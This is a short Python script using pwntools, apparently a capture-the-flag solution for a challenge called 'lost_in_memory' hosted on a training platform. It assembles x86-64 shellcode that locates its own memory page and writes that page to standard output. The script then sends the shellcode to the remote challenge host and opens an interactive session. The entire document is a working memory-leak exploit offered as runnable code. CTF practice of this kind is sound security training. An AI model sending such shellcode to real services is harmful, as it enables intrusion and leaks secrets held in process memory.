from pwn import *
context.arch = "amd64"

shellcode = asm("""
    lea rsi, [rip]
    and rsi, -0x1000
    xor edi, edi
    inc edi
    mov edx, 0x1000
    xor eax, eax
    inc eax
    syscall
    xor edi, edi
    mov eax, 60
    syscall
""")
p = remote("f1f573e73845493290a26548a5d4fc07.runner001.training.offensivedefensive.it", 443, ssl=True)

#p = gdb.debug("./lost_in_memory")
p.send(shellcode)
p.interactive()


